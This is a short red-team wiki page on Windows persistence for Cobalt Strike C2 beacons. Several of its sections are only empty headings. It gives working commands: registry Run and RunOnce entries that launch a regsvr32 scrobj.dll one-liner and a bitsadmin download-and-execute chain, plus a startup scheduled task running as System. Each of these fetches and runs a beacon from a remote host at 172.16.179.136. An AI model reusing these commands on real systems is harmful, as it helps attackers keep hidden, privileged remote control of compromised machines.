# Persistence Techniques #
This wiki will provide various methods for maintaining C2 persistence on a system. Most of the examples utilize Cobalt Strike payloads due to the simplicity of generating the various payload formats using this tool but the concepts here are intended to be tool agnostic. The commands and tools run in this guide assume privileged access such as Admin prompt without UAC or SYSTEM level access.

## Registry Keys ##

Use the below techniques to add a key to run a one-liner command to any of the following paths:
* `HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`
* `HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce`
* `HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`
* `HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce`

**Using CLI with Reg.exe:**
```
reg add "[path to key]" /v "[key name]" /t "[key type]" /F /D "[command or path to executable]"
```

Example: Adding a regsvr32 one-liner to execute a beacon
```
reg add "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" /V Beacon /t REG_SZ /F /D "regsvr32 /s /n /u /i:http://172.16.179.136:80/a scrobj.dll"
```

**Using PowerShell with New-ItemProperty:**

New-ItemProperty

```
New-ItemProperty -Path "[path to key]" -Name "[name of key]" -Value "[command or path to executable]"
```

Example: Adding a bitsadmin one-liner to execute a beacon

```
New-ItemProperty -Path "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce" -Name "Beacon" -Value "cmd.exe /c bitsadmin /transfer 9bc7 http://172.16.179.136:80/acc %APPDATA%\9bc7.exe&%APPDATA%\9bc7.exe&del %APPDATA%\9bc7.exe"
```

**Using the GUI:**

### Adding Stealth ###

**Fileless One-Liners**

**Null Byte Key Names**


## Service DLLs/Exes ##

**Creating a New Service:**

**Replacing Executable of Existing Service:**

**DLL Injection:**

## Adding Local Admin ##
## Sticky Keys ##
## Web Shell ##
## Office Macro Template ##
## DACLs/Domain Users ##
## Scheduled Tasks ##

`schtasks /create /tn callback /tr "regsvr32 /s /n /u /i:http://172.16.179.136:80/a scrobj.dll" /sc onstart /ru System` 

***

## Additional Resources ##

* <https://gist.github.com/subTee/24c7d8e1ff0f5602092f58cbb3f7d302>